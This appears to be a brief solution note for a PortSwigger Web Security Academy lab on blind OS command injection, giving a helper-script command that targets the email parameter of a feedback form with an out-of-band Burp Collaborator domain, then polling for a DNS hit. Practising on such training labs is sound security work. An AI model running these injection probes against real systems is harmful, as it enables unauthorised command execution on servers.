# Blind OS command injection with out-of-band interaction

https://portswigger.net/web-security/os-command-injection/lab-blind-out-of-band

## Exploit

1. `python -m lib.cmdi.oob <lab-url> <collaborator-domain> --path /feedback/submit --param email --base x --body 'csrf=<csrf>&name=x&email=x&subject=x&message=x'` (needs Burp Collaborator)
2. Poll Collaborator; a DNS interaction solves the lab.
